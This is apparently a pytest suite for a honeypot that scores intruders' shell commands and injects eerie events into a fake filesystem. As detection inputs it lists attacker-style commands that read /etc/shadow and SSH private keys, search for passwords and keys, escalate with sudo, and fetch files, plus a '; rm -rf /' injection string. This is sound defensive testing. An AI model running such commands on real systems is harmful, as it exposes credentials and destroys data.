"""Tests for honeypot/haunt.py: scoring and levels (R3.4, R3.5), then haunt events (R3.6-R3.11).

Scores follow design.md section 7.2: sensitive files +3, user or process enumeration +1,
credential search +2, privilege escalation +3, download or execute +2. A category counts
once per command, and the categories add up.

The event tests (second half of this file) follow design.md section 7.3. They build a small
virtual filesystem by hand, pass a seeded random.Random to maybe_event, and set EVENT_CHANCE to
1.0 where an event must fire.
"""

import random
import re
from collections.abc import Iterator
from contextlib import contextmanager
from datetime import UTC, datetime, timedelta
from itertools import combinations

import pytest
from hypothesis import given
from hypothesis import strategies as st

from honeypot import haunt
from honeypot.commands.engine import CommandResult, Context, execute, home_dir
from honeypot.haunt import (
    COOLDOWN_SECONDS,
    TEMPLATES,
    HauntState,
    Template,
    Turn,
    maybe_event,
    prompt_cwd,
    score_command,
    update,
)
from honeypot.vfs import Node, VirtualFS

SENSITIVE = 3
ENUMERATION = 1
CREDENTIAL_SEARCH = 2
PRIVESC = 3
DOWNLOAD = 2

# One command per category that triggers that category and no other.
CATEGORY_COMMANDS = {
    "sensitive": ("cat /etc/shadow", SENSITIVE),
    "enumeration": ("ps aux", ENUMERATION),
    "credential_search": ("grep -r secret /var/log", CREDENTIAL_SEARCH),
    "privesc": ("sudo -l", PRIVESC),
    "download": ("wget http://example.com/a.txt", DOWNLOAD),
}


# ---------------------------------------------------------------------------
# Each category
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("line", ["", "ls -la", "pwd", "cd /tmp", "echo hello", "whoami"])
def test_r3_4_ordinary_commands_score_zero(line):
    assert score_command(line) == 0


@pytest.mark.parametrize(
    "line",
    [
        "cat /etc/shadow",
        "cat ~/.ssh/id_rsa",
        "cat id_ed25519",
        "ls ~/.ssh/",
        "cat .env",
        "cat backup_db.sql",
    ],
)
def test_r3_4_sensitive_file_scores_3(line):
    assert score_command(line) == SENSITIVE


@pytest.mark.parametrize(
    "line",
    [
        "cat /etc/passwd",
        "cat /etc/group",
        "ps aux",
        "who",
        "w",
        "last",
        "netstat -an",
        "ss -tlnp",
        "ifconfig",
    ],
)
def test_r3_4_user_or_process_enumeration_scores_1(line):
    assert score_command(line) == ENUMERATION


@pytest.mark.parametrize(
    "line",
    [
        "grep -r secret /var/log",
        "grep -ri pass .",
        "grep key notes.txt",
        "find / -name *.pem",
        "find / -name *.key",
    ],
)
def test_r3_4_credential_search_scores_2(line):
    assert score_command(line) == CREDENTIAL_SEARCH


@pytest.mark.parametrize(
    "line",
    [
        "grep foo notes.txt",
        "find / -name notes",
        "cat secret",
        "echo password",
        "ls *.pem",
    ],
)
def test_r3_4_credential_search_needs_both_the_tool_and_the_target(line):
    assert score_command(line) == 0


@pytest.mark.parametrize("line", ["sudo -l", "sudo cat notes", "su root", "su -"])
def test_r3_4_privilege_escalation_scores_3(line):
    assert score_command(line) == PRIVESC


@pytest.mark.parametrize(
    "line",
    [
        "wget http://example.com/a.txt",
        "curl http://example.com/a.txt",
        "tftp 10.0.0.1",
        "ftp example.com",
        "chmod +x run",
        "bash ./run",
    ],
)
def test_r3_4_download_or_execute_scores_2(line):
    assert score_command(line) == DOWNLOAD


def test_r3_4_chmod_without_execute_bit_scores_0():
    assert score_command("chmod 644 notes") == 0


# ---------------------------------------------------------------------------
# Categories add up
# ---------------------------------------------------------------------------


def test_r3_4_two_categories_add():
    assert score_command("sudo cat /etc/shadow") == SENSITIVE + PRIVESC


def test_r3_4_all_five_categories_add():
    line = "sudo cat /etc/shadow /etc/passwd; grep pass notes; wget http://example.com/a.txt"
    assert score_command(line) == SENSITIVE + ENUMERATION + CREDENTIAL_SEARCH + PRIVESC + DOWNLOAD
    assert score_command(line) == 11


def _subsets():
    names = list(CATEGORY_COMMANDS)
    for size in range(1, len(names) + 1):
        yield from combinations(names, size)


@pytest.mark.parametrize("names", list(_subsets()), ids=lambda names: "+".join(names))
def test_r3_4_any_combination_of_categories_scores_the_sum(names):
    line = " ; ".join(CATEGORY_COMMANDS[name][0] for name in names)
    assert score_command(line) == sum(CATEGORY_COMMANDS[name][1] for name in names)


# ---------------------------------------------------------------------------
# Each category counts once per command
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("cat /etc/shadow /home/u/.ssh/id_rsa .env backup_db", SENSITIVE),
        ("cat /etc/passwd /etc/group; ps; who; w; last", ENUMERATION),
        ("grep pass secret key notes; find / -name x.pem -name y.key", CREDENTIAL_SEARCH),
        ("sudo su; sudo -l; su -", PRIVESC),
        ("wget http://a; curl http://b; ./c; chmod +x d", DOWNLOAD),
    ],
)
def test_r3_4_a_category_counts_once_per_command(line, expected):
    assert score_command(line) == expected


def test_r3_4_the_same_trigger_repeated_counts_once():
    assert score_command("sudo; sudo; sudo; sudo") == PRIVESC


# ---------------------------------------------------------------------------
# Case-insensitivity
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("name", list(CATEGORY_COMMANDS))
def test_r3_4_scoring_ignores_case(name):
    line, expected = CATEGORY_COMMANDS[name]
    assert score_command(line.upper()) == expected
    assert score_command(line.swapcase()) == expected
    assert score_command(line.title()) == expected


def test_r3_4_chmod_plus_x_ignores_case():
    assert score_command("CHMOD +X run") == DOWNLOAD


# ---------------------------------------------------------------------------
# Whole words, not substrings
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("line", ["echo https", "cat https.txt", "echo https://example.com"])
def test_r3_4_https_does_not_match_ps(line):
    assert score_command(line) == 0


def test_r3_4_ps_alone_still_matches():
    assert score_command("ps") == ENUMERATION


# ---------------------------------------------------------------------------
# R3.5: the level never decreases and never leaves 0..3
# ---------------------------------------------------------------------------

INTERESTING_LINES = [line for line, _score in CATEGORY_COMMANDS.values()]

# Independent draws, so elapsed time and command count may go down between updates. That is
# harsher than a real session, where both only grow, and the level must still hold.
updates = st.lists(
    st.tuples(
        st.one_of(st.text(max_size=200), st.sampled_from(INTERESTING_LINES)),
        st.floats(min_value=0, max_value=10_000, allow_nan=False, allow_infinity=False),
        st.integers(min_value=0, max_value=200),
    ),
    max_size=60,
)


@given(updates)
def test_r3_5_level_never_decreases_and_stays_between_0_and_3(sequence):
    state = HauntState()
    previous = state.level
    assert previous == 0
    for line, elapsed, count in sequence:
        update(state, line, elapsed, count)
        assert 0 <= state.level <= 3
        assert state.level >= previous
        previous = state.level


# ===========================================================================
# Haunt events: maybe_event and the 9 templates v1 implements (design.md 7.3)
# ===========================================================================

WALL = datetime(2026, 11, 20, 12, 0, tzinfo=UTC)
OLD = datetime(2024, 1, 1, tzinfo=UTC)
ALL_IDS = {t.template_id for t in TEMPLATES}
V1_IDS = ["L1-01", "L1-02", "L1-03", "L2-01", "L2-02", "L2-05", "L3-01", "L3-03", "L3-05"]

ALWAYS_FIRE = {1: 1.0, 2: 1.0, 3: 1.0}
NEVER_FIRE = {1: 0.0, 2: 0.0, 3: 0.0}

SYSLOG_LINE = (
    "2026-11-16T06:25:03.340102+00:00 web-prod-01 systemd[1]: "
    "logrotate.service: Deactivated successfully.\n"
)
SYSLOG_CONTENT = SYSLOG_LINE * 2
# One syslog entry: ISO 8601 with microseconds and an explicit offset, then host and message.
SYSLOG_ENTRY = re.compile(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{6}\+00:00 web-prod-01 \S+: .+\n")

SESSION_MESSAGE = "SESSION ACTIVE: You have been here for 00:07:32.\n"
STILL_HERE_CONTENT = "You already looked here.\n"
README_LAST_CONTENT = (
    "The terminal remembers what you typed. It has been waiting for the next command.\n"
)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _mkdirs(root: Node, path: str) -> Node:
    node = root
    for name in [part for part in path.split("/") if part]:
        if name not in node.children:
            node.children[name] = Node(name, "dir", 0o755, "root", "root", OLD)
        node = node.children[name]
    return node


def make_ctx(
    username: str = "root",
    cwd: str = "/root",
    files: dict[str, str] | None = None,
    with_home: bool = True,
) -> Context:
    """A small VFS: /var/log (with a syslog), /tmp, the user's home (optional) and cwd, plus
    files in cwd."""
    root = Node("", "dir", 0o755, "root", "root", OLD)
    for path in ("/var/log", "/tmp", cwd):
        _mkdirs(root, path)
    log_dir = _mkdirs(root, "/var/log")
    log_dir.children["syslog"] = Node(
        "syslog", "file", 0o640, "syslog", "adm", OLD, content=SYSLOG_CONTENT
    )
    if with_home:
        _mkdirs(root, home_dir(username))
    cwd_node = _mkdirs(root, cwd)
    for name, content in (files or {}).items():
        cwd_node.children[name] = Node(name, "file", 0o644, "root", "root", OLD, content=content)
    return Context(vfs=VirtualFS(root), cwd=cwd, username=username, hostname="web-prod-01")


def node_at(ctx: Context, path: str) -> Node | None:
    return ctx.vfs.resolve("/", path)


def tree_paths(node: Node, prefix: str = "") -> set[str]:
    paths: set[str] = set()
    for name, child in node.children.items():
        path = f"{prefix}/{name}"
        paths.add(path)
        paths |= tree_paths(child, path)
    return paths


def make_turn(line: str, elapsed: float = 100.0) -> Turn:
    return Turn(line=line, elapsed_seconds=elapsed, wall_time=WALL)


def by_id(template_id: str) -> Template:
    (template,) = [t for t in TEMPLATES if t.template_id == template_id]
    return template


def apply_template(
    template_id: str,
    ctx: Context,
    line: str,
    elapsed: float = 100.0,
    state: HauntState | None = None,
    result: CommandResult | None = None,
) -> CommandResult:
    return by_id(template_id).apply(
        state if state is not None else HauntState(),
        ctx,
        result if result is not None else CommandResult(stdout="out\n"),
        make_turn(line, elapsed),
    )


def assert_new_file(ctx: Context, path: str, content: str) -> None:
    node = node_at(ctx, path)
    assert node is not None
    assert node.kind == "file"
    assert node.content == content
    assert node.owner == ctx.username
    assert node.group == ctx.username
    assert node.mode == 0o644
    assert node.mtime == WALL


@contextmanager
def event_chance(chances: dict[int, float]) -> Iterator[None]:
    # monkeypatch fixtures can't be used inside @given tests, so patch with a context.
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(haunt, "EVENT_CHANCE", chances)
        yield


@pytest.fixture
def always_fire(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(haunt, "EVENT_CHANCE", ALWAYS_FIRE)


def rng(seed: int = 0) -> random.Random:
    return random.Random(seed)


# ---------------------------------------------------------------------------
# The v1 template set
# ---------------------------------------------------------------------------


def test_r3_6_v1_implements_these_nine_templates_three_per_level():
    assert [t.template_id for t in TEMPLATES] == V1_IDS
    assert [t.level for t in TEMPLATES] == [1, 1, 1, 2, 2, 2, 3, 3, 3]
    for template in TEMPLATES:
        assert template.template_id.startswith(f"L{template.level}-")


# ---------------------------------------------------------------------------
# No event: level 0, cooldown, no trigger fits, chance not met
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("line", ["ls", "ls -l", "whoami", "cat /etc/shadow", "cd /var/log", ""])
def test_r3_6_no_event_at_level_0(always_fire, line):
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState(level=0)
    assert maybe_event(state, ctx, make_turn(line), rng()) is None
    assert state.fired == set()
    assert state.last_event_at is None


@pytest.mark.parametrize("elapsed", [100.0, 100.0 + COOLDOWN_SECONDS - 0.001, 114.0])
def test_r3_10_no_event_inside_the_cooldown(always_fire, elapsed):
    ctx = make_ctx()
    state = HauntState(level=3, last_event_at=100.0)
    assert maybe_event(state, ctx, make_turn("pwd", elapsed), rng()) is None
    # A refused call changes nothing: the cooldown is not restarted.
    assert state.fired == set()
    assert state.last_event_at == 100.0


def test_r3_10_the_cooldown_ends_exactly_15_seconds_after_the_last_event(always_fire):
    assert COOLDOWN_SECONDS == 15.0
    ctx = make_ctx()
    state = HauntState(level=3, last_event_at=100.0)
    event = maybe_event(state, ctx, make_turn("pwd", 115.0), rng())
    assert event is not None
    assert state.last_event_at == 115.0


def test_r3_10_the_cooldown_is_counted_from_the_last_event_not_the_last_command(always_fire):
    ctx = make_ctx()
    state = HauntState(level=3)
    assert maybe_event(state, ctx, make_turn("pwd", 100.0), rng(1)) is not None
    # Blocked commands in between do not push the end of the cooldown back.
    assert maybe_event(state, ctx, make_turn("pwd", 105.0), rng(2)) is None
    assert maybe_event(state, ctx, make_turn("pwd", 114.9), rng(3)) is None
    assert maybe_event(state, ctx, make_turn("pwd", 115.0), rng(4)) is not None
    assert state.last_event_at == 115.0
    assert len(state.fired) == 2


def test_r3_10_the_cooldown_reads_turn_elapsed_seconds_and_not_the_wall_clock(always_fire):
    ctx = make_ctx()
    far_future = datetime(2099, 1, 1, tzinfo=UTC)
    inside = Turn(line="pwd", elapsed_seconds=105.0, wall_time=far_future)
    state = HauntState(level=3, last_event_at=100.0)
    assert maybe_event(state, ctx, inside, rng()) is None

    outside = Turn(line="pwd", elapsed_seconds=130.0, wall_time=WALL)
    assert maybe_event(state, ctx, outside, rng()) is not None


@pytest.mark.parametrize(
    ("level", "line"),
    [
        (1, "pwd"),
        (1, "whoami"),
        (1, "cat /etc/shadow"),  # fits L2-05, but the level is only 1
        (2, "pwd"),  # L2-01 needs a home directory; there is none below
        (2, "cat notes"),
    ],
)
def test_r3_6_no_event_when_no_trigger_fits(always_fire, level, line):
    ctx = make_ctx(username="ghost", cwd="/tmp", with_home=False)
    state = HauntState(level=level)
    assert maybe_event(state, ctx, make_turn(line), rng()) is None
    assert state.fired == set()
    assert state.last_event_at is None


def test_r3_6_a_template_of_a_higher_level_never_fires_early(always_fire):
    # "cat /etc/shadow" fits L2-05, and "pwd" fits L3-01 and L3-05, but the level is too low.
    ctx = make_ctx()
    for level, line in [(1, "cat /etc/shadow"), (2, "pwd")]:
        state = HauntState(level=level)
        event = maybe_event(state, ctx, make_turn(line), rng())
        assert event is None or event.level <= level


def test_r3_6_chance_zero_means_no_event_and_leaves_the_state_alone():
    ctx = make_ctx()
    with event_chance(NEVER_FIRE):
        for seed in range(20):
            state = HauntState(level=3)
            assert maybe_event(state, ctx, make_turn("pwd"), rng(seed)) is None
            assert state.fired == set()
            assert state.last_event_at is None


def test_r3_6_chance_one_means_an_event_whenever_a_trigger_fits(always_fire):
    ctx = make_ctx()
    for seed in range(20):
        assert maybe_event(HauntState(level=3), ctx, make_turn("pwd"), rng(seed)) is not None


def test_r3_6_the_draw_decides_whether_an_allowed_event_fires():
    # Chance 0.5: the first draw of Random(seed) is below 0.5 for some seeds and not others.
    ctx = make_ctx()
    outcomes = {}
    with event_chance({1: 0.5, 2: 0.5, 3: 0.5}):
        for seed in range(30):
            first_draw = random.Random(seed).random()
            state = HauntState(level=3)
            event = maybe_event(state, ctx, make_turn("pwd"), rng(seed))
            assert (event is not None) == (first_draw < 0.5)
            outcomes[seed] = event is not None
            if event is None:
                assert state.fired == set()
                assert state.last_event_at is None
    assert set(outcomes.values()) == {True, False}


# ---------------------------------------------------------------------------
# At most one event per call
# ---------------------------------------------------------------------------


def test_r3_6_one_call_returns_one_event_even_when_many_triggers_fit(always_fire):
    ctx = make_ctx(files={"notes.txt": "abc"})
    for seed in range(20):
        state = HauntState(level=3)
        # "ls -l" fits L1-01, L1-03, L2-01, L3-01 and L3-05 at once.
        event = maybe_event(state, ctx, make_turn("ls -l"), rng(seed))
        assert isinstance(event, Template)
        assert state.fired == {event.template_id}
        assert state.last_event_at == 100.0
        # The second event has to wait out the cooldown.
        assert maybe_event(state, ctx, make_turn("ls -l", 101.0), rng(seed)) is None
        assert state.fired == {event.template_id}


# ---------------------------------------------------------------------------
# No template fires twice in a session (Hypothesis)
# ---------------------------------------------------------------------------

SESSION_COMMANDS = [
    "ls",
    "ls -l",
    "ls -la",
    "pwd",
    "whoami",
    "cd /var/log",
    "ls /var/log",
    "cat /var/log/syslog",
    "cat /etc/shadow",
    "cat ~/.ssh/id_rsa",
    "cat /etc/passwd",
    "sudo -l",
    "wget http://example.com/a.txt",
]

command_lines = st.one_of(st.sampled_from(SESSION_COMMANDS), st.text(max_size=40))
session_steps = st.lists(
    st.tuples(command_lines, st.floats(min_value=0, max_value=40, allow_nan=False)),
    min_size=1,
    max_size=80,
)


@given(seed=st.integers(min_value=0, max_value=2**32 - 1), steps=session_steps)
def test_r3_6_no_template_fires_twice_in_a_session_and_each_call_fires_at_most_one(seed, steps):
    ctx = make_ctx(files={"notes.txt": "abc"})
    state = HauntState()
    generator = rng(seed)
    elapsed = 0.0
    fired_in_order: list[str] = []
    last_event_time: float | None = None

    with event_chance(ALWAYS_FIRE):
        for count, (line, step) in enumerate(steps, start=1):
            elapsed += step
            update(state, line, elapsed, count)
            before = set(state.fired)
            turn = make_turn(line, elapsed)

            event = maybe_event(state, ctx, turn, generator)

            if event is None:
                assert state.fired == before
                continue
            assert event.template_id not in before
            assert state.fired == before | {event.template_id}
            assert event.level <= state.level
            if last_event_time is not None:
                assert elapsed - last_event_time >= COOLDOWN_SECONDS
            last_event_time = elapsed
            fired_in_order.append(event.template_id)
            event.apply(state, ctx, CommandResult(stdout="out\n"), turn)

    assert len(fired_in_order) == len(set(fired_in_order))
    assert set(fired_in_order) == state.fired
    assert state.fired <= ALL_IDS


# ---------------------------------------------------------------------------
# Each template: trigger, then effect, then selection through maybe_event
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("line", ["ls", "ls -l", "ls /tmp", "ls -la /var/log"])
def test_r3_6_l1_01_triggers_on_ls(line):
    assert by_id("L1-01").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize("line", ["pwd", "lsof", "echo ls", "cat ls", ""])
def test_r3_6_l1_01_does_not_trigger_on_other_commands(line):
    assert not by_id("L1-01").trigger(make_ctx(), make_turn(line))


def test_r3_7_l1_01_adds_an_empty_dot_cache_old_to_the_current_directory():
    ctx = make_ctx(cwd="/tmp")
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x\n", stderr="y\n", exit_status=3)
    assert apply_template("L1-01", ctx, "ls", result=result) == result
    assert tree_paths(ctx.vfs.root) - before == {"/tmp/.cache.old"}
    assert_new_file(ctx, "/tmp/.cache.old", "")


@pytest.mark.parametrize(
    "line",
    ["cat /var/log/syslog", "cat -n /var/log/syslog", "cat /etc/hostname /var/log/syslog"],
)
def test_r3_6_l1_02_triggers_on_cat_of_var_log_syslog(line):
    assert by_id("L1-02").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize(
    "line",
    [
        "ls /var/log/syslog",
        "less /var/log/syslog",
        "head /var/log/syslog",
        "echo cat /var/log/syslog",
        "cat /var/log/auth.log",
        "cat /var/log",
        "cat syslog",
        "cat",
        "",
    ],
)
def test_r3_6_l1_02_does_not_trigger_on_other_commands(line):
    assert not by_id("L1-02").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize(
    "line", ["cat /var/log/syslog.1", "cat /var/log/syslogx", "cat /var/log/syslog/x"]
)
def test_r3_6_l1_02_does_not_trigger_on_a_different_file_that_starts_with_the_same_path(line):
    assert not by_id("L1-02").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize(
    ("cwd", "line"),
    [
        ("/var/log", "cat syslog"),
        ("/var/log", "cat ./syslog"),
        ("/var/log", "cat ../log/syslog"),
        ("/root", "cat ../var/log/syslog"),
        ("/root", "cat /var/log/../log/syslog"),
        ("/tmp", "cat -n ../var/log/syslog"),
        ("/var/log", "cat /etc/hostname syslog"),
    ],
)
def test_r3_6_l1_02_triggers_when_a_relative_path_resolves_to_var_log_syslog(cwd, line):
    assert by_id("L1-02").trigger(make_ctx(cwd=cwd), make_turn(line))


@pytest.mark.parametrize(
    ("cwd", "line"),
    [
        ("/root", "cat syslog"),  # /root/syslog is a different (missing) file
        ("/tmp", "cat syslog"),
        ("/var/log", "cat syslog.1"),
        ("/var/log", "cat auth.log"),
        ("/var/log", "cat ../syslog"),  # /var/syslog
        ("/root", "cat ../log/syslog"),  # /log/syslog
        ("/var/log", "ls syslog"),
    ],
)
def test_r3_6_l1_02_does_not_trigger_when_the_path_resolves_elsewhere(cwd, line):
    assert not by_id("L1-02").trigger(make_ctx(cwd=cwd), make_turn(line))


def test_r3_6_l1_02_needs_the_syslog_file_to_exist():
    ctx = make_ctx()
    var_log = node_at(ctx, "/var/log")
    del var_log.children["syslog"]
    assert not by_id("L1-02").trigger(ctx, make_turn("cat /var/log/syslog"))

    # A directory with that name is not a file either.
    var_log.children["syslog"] = Node("syslog", "dir", 0o755, "root", "root", OLD)
    assert not by_id("L1-02").trigger(ctx, make_turn("cat /var/log/syslog"))


@pytest.mark.parametrize(
    ("wall_time", "stamp"),
    [
        (WALL, "2026-11-20T12:07:00.000000+00:00"),
        (datetime(2026, 11, 20, 12, 0, 3, 250000, tzinfo=UTC), "2026-11-20T12:07:03.250000+00:00"),
        # 7 minutes can carry over into the next day.
        (datetime(2026, 11, 20, 23, 58, 1, 123456, tzinfo=UTC), "2026-11-21T00:05:01.123456+00:00"),
    ],
)
def test_r3_7_l1_02_entry_is_seven_minutes_after_wall_time_in_the_files_iso_format(
    wall_time, stamp
):
    ctx = make_ctx()
    turn = Turn(line="cat /var/log/syslog", elapsed_seconds=100.0, wall_time=wall_time)
    result = by_id("L1-02").apply(HauntState(), ctx, CommandResult(stdout=SYSLOG_CONTENT), turn)

    entry = result.stdout.removeprefix(SYSLOG_CONTENT)
    assert SYSLOG_ENTRY.fullmatch(entry)
    assert entry.startswith(f"{stamp} web-prod-01 ")
    # The existing entries use the same shape, so the new line does not stand out by format.
    assert all(SYSLOG_ENTRY.fullmatch(line) for line in SYSLOG_CONTENT.splitlines(keepends=True))
    assert datetime.fromisoformat(entry.split(" ", 1)[0]) == wall_time + timedelta(minutes=7)


def test_r3_7_l1_02_is_appended_to_both_the_output_and_the_file():
    ctx = make_ctx()
    original = execute(ctx, "cat /var/log/syslog")
    assert original.stdout == SYSLOG_CONTENT

    result = apply_template("L1-02", ctx, "cat /var/log/syslog", result=original)

    entry = result.stdout.removeprefix(SYSLOG_CONTENT)
    assert SYSLOG_ENTRY.fullmatch(entry)
    assert result.stderr == original.stderr
    assert result.exit_status == original.exit_status
    assert node_at(ctx, "/var/log/syslog").content == SYSLOG_CONTENT + entry
    # State consistency: the next cat shows the same entry, in the same place.
    assert execute(ctx, "cat /var/log/syslog").stdout == SYSLOG_CONTENT + entry


def test_r3_7_l1_02_adds_a_missing_newline_to_both_the_output_and_the_file():
    ctx = make_ctx()
    syslog = node_at(ctx, "/var/log/syslog")
    syslog.content = "no newline at the end"
    result = apply_template(
        "L1-02", ctx, "cat /var/log/syslog", result=CommandResult(stdout="no newline at the end")
    )
    assert result.stdout.startswith("no newline at the end\n")
    assert SYSLOG_ENTRY.fullmatch(result.stdout.removeprefix("no newline at the end\n"))
    assert syslog.content == result.stdout


def test_r3_7_l1_02_clears_a_display_size_so_ls_shows_the_longer_file():
    ctx = make_ctx()
    syslog = node_at(ctx, "/var/log/syslog")
    syslog.size = 5
    apply_template("L1-02", ctx, "cat /var/log/syslog")
    assert syslog.size is None


def test_r3_7_l1_02_leaves_the_output_of_a_failed_cat_unchanged():
    ctx = make_ctx()
    failed = CommandResult(
        stdout="", stderr="cat: /var/log/syslog: Permission denied\n", exit_status=1
    )
    assert apply_template("L1-02", ctx, "cat /var/log/syslog", result=failed) == failed


def test_r3_6_l1_02_is_the_only_level_1_event_for_cat_of_syslog(always_fire):
    # No forcing here: at level 1 nothing else fits this command, so L1-02 is chosen.
    ctx = make_ctx()
    state = HauntState(level=1)
    event = maybe_event(state, ctx, make_turn("cat /var/log/syslog"), rng())
    assert event is not None
    assert event.template_id == "L1-02"


@pytest.mark.parametrize("line", ["ls -l", "ls -la", "ls -al", "ls -a -l"])
def test_r3_6_l1_03_triggers_on_a_long_ls_of_the_current_directory(line):
    ctx = make_ctx(files={"notes.txt": "abc"})
    assert by_id("L1-03").trigger(ctx, make_turn(line))


@pytest.mark.parametrize("line", ["ls", "ls -a", "ls -l /tmp", "ls /tmp", "pwd", "cat -l", ""])
def test_r3_6_l1_03_does_not_trigger_on_other_commands(line):
    ctx = make_ctx(files={"notes.txt": "abc"})
    assert not by_id("L1-03").trigger(ctx, make_turn(line))


def test_r3_6_l1_03_needs_a_file_that_this_ls_shows():
    empty = make_ctx()
    assert not by_id("L1-03").trigger(empty, make_turn("ls -l"))

    hidden_only = make_ctx(files={".hidden": "x"})
    assert not by_id("L1-03").trigger(hidden_only, make_turn("ls -l"))
    assert by_id("L1-03").trigger(hidden_only, make_turn("ls -la"))


def test_r3_7_l1_03_adds_512_to_the_displayed_size_of_the_first_visible_file():
    ctx = make_ctx(files={"b.txt": "abcd", "a.txt": "xyz", ".hidden": "h"})
    ctx.vfs.resolve("/", "/root/a.txt").size = 1000  # a placeholder with a display size
    before_mtime = node_at(ctx, "/root/a.txt").mtime
    before_paths = tree_paths(ctx.vfs.root)

    assert apply_template("L1-03", ctx, "ls -l") == CommandResult(stdout="out\n")

    assert node_at(ctx, "/root/a.txt").size == 1512
    assert node_at(ctx, "/root/a.txt").content == "xyz"
    assert node_at(ctx, "/root/a.txt").mtime == before_mtime
    assert node_at(ctx, "/root/b.txt").size is None
    assert node_at(ctx, "/root/.hidden").size is None
    assert tree_paths(ctx.vfs.root) == before_paths


def test_r3_7_l1_03_uses_the_content_length_when_there_is_no_display_size():
    ctx = make_ctx(files={"a.txt": "xyz"})
    apply_template("L1-03", ctx, "ls -l")
    assert node_at(ctx, "/root/a.txt").size == 3 + 512


def test_r3_7_l1_03_with_dash_a_may_pick_a_hidden_file():
    ctx = make_ctx(files={"a.txt": "xyz", ".hidden": "h"})
    apply_template("L1-03", ctx, "ls -la")
    assert node_at(ctx, "/root/.hidden").size == 1 + 512
    assert node_at(ctx, "/root/a.txt").size is None


def test_r3_7_l1_03_the_next_ls_l_shows_a_different_size_for_the_same_file():
    ctx = make_ctx(cwd="/var/log", files={"a.log": "xyz"})

    def size_shown() -> int:
        (row,) = [r for r in execute(ctx, "ls -l").stdout.splitlines() if r.endswith(" a.log")]
        return int(row.split()[4])

    assert size_shown() == 3
    apply_template("L1-03", ctx, "ls -l")
    assert size_shown() == 3 + 512


def test_r3_6_l2_01_triggers_when_the_home_directory_exists():
    assert by_id("L2-01").trigger(make_ctx(), make_turn("pwd"))
    assert by_id("L2-01").trigger(make_ctx(username="deploy"), make_turn("pwd"))


def test_r3_6_l2_01_does_not_trigger_without_a_home_directory():
    ctx = make_ctx(username="ghost", cwd="/tmp", with_home=False)
    assert not by_id("L2-01").trigger(ctx, make_turn("pwd"))


@pytest.mark.parametrize(
    ("line", "name"),
    [
        ("cat /etc/passwd", "cat_etc_passwd"),
        ("LS -LA", "ls_la"),
        ("whoami", "whoami"),
        ("  cd   /var/log  ", "cd_var_log"),
        ("../../etc/passwd", "etc_passwd"),
        ("; rm -rf /", "rm_rf"),
        ("ls\x00evil\n", "ls_evil"),
        ("!!!", "untitled"),
        ("", "untitled"),
        ("\u00c4\u00d6\u202e", "untitled"),
        ("a" * 100, "a" * 32),
    ],
)
def test_r3_7_l2_01_names_the_file_after_the_latest_command(line, name):
    ctx = make_ctx(cwd="/var/log")
    before = tree_paths(ctx.vfs.root)
    apply_template("L2-01", ctx, line)
    # In the home directory, not the current one, and nowhere else.
    assert tree_paths(ctx.vfs.root) - before == {f"/root/{name}"}
    assert_new_file(ctx, f"/root/{name}", "")


def test_r3_7_l2_01_does_nothing_without_a_home_directory():
    ctx = make_ctx(username="ghost", cwd="/tmp", with_home=False)
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x")
    assert apply_template("L2-01", ctx, "pwd", result=result) == result
    assert tree_paths(ctx.vfs.root) == before


@given(st.text())
def test_r3_7_l2_01_filename_never_contains_anything_outside_a_z_0_9_underscore(line):
    ctx = make_ctx()
    home = node_at(ctx, "/root")
    before = tree_paths(ctx.vfs.root)

    apply_template("L2-01", ctx, line)

    created = tree_paths(ctx.vfs.root) - before
    assert len(created) == 1
    (path,) = created
    assert path.startswith("/root/")
    name = path.removeprefix("/root/")
    assert re.fullmatch(r"[a-z0-9_]{1,32}", name)
    assert home.children[name].kind == "file"
    assert home.children[name].content == ""


def test_r3_6_l2_02_triggers_on_whoami_only():
    ctx = make_ctx()
    assert by_id("L2-02").trigger(ctx, make_turn("whoami"))
    assert by_id("L2-02").trigger(ctx, make_turn("whoami extra"))
    for line in ["who", "id", "echo whoami", "pwd", ""]:
        assert not by_id("L2-02").trigger(ctx, make_turn(line))


def test_r3_7_l2_02_whoami_answers_deploy():
    ctx = make_ctx(username="root")
    before = tree_paths(ctx.vfs.root)
    result = apply_template("L2-02", ctx, "whoami", result=CommandResult(stdout="root\n"))
    assert result == CommandResult(stdout="deploy\n", stderr="", exit_status=0)
    assert tree_paths(ctx.vfs.root) == before


def test_r3_7_l2_02_answers_admin_when_the_user_is_deploy():
    ctx = make_ctx(username="deploy", cwd="/home/deploy")
    result = apply_template("L2-02", ctx, "whoami", result=CommandResult(stdout="deploy\n"))
    assert result.stdout == "admin\n"


def test_r3_7_l2_02_leaves_a_failed_command_alone():
    failed = CommandResult(stdout="", stderr="whoami: oops\n", exit_status=1)
    assert apply_template("L2-02", make_ctx(), "whoami", result=failed) == failed


@pytest.mark.parametrize(
    "line",
    ["cat /etc/shadow", "cat ~/.ssh/id_rsa", "cat .env", "cat backup_db.sql", "cat id_ed25519"],
)
def test_r3_6_l2_05_triggers_on_cat_of_a_sensitive_file(line):
    assert by_id("L2-05").trigger(make_ctx(), make_turn(line))


@pytest.mark.parametrize(
    "line",
    ["cat /etc/passwd", "cat notes", "less /etc/shadow", "echo cat /etc/shadow", "ls ~/.ssh/", ""],
)
def test_r3_6_l2_05_does_not_trigger_on_other_commands(line):
    assert not by_id("L2-05").trigger(make_ctx(), make_turn(line))


def test_r3_7_l2_05_adds_dot_still_here_to_the_current_directory():
    ctx = make_ctx(cwd="/var/log")
    before = tree_paths(ctx.vfs.root)
    result = CommandResult(stdout="x")
    assert apply_template("L2-05", ctx, "cat /etc/shadow", result=result) == result
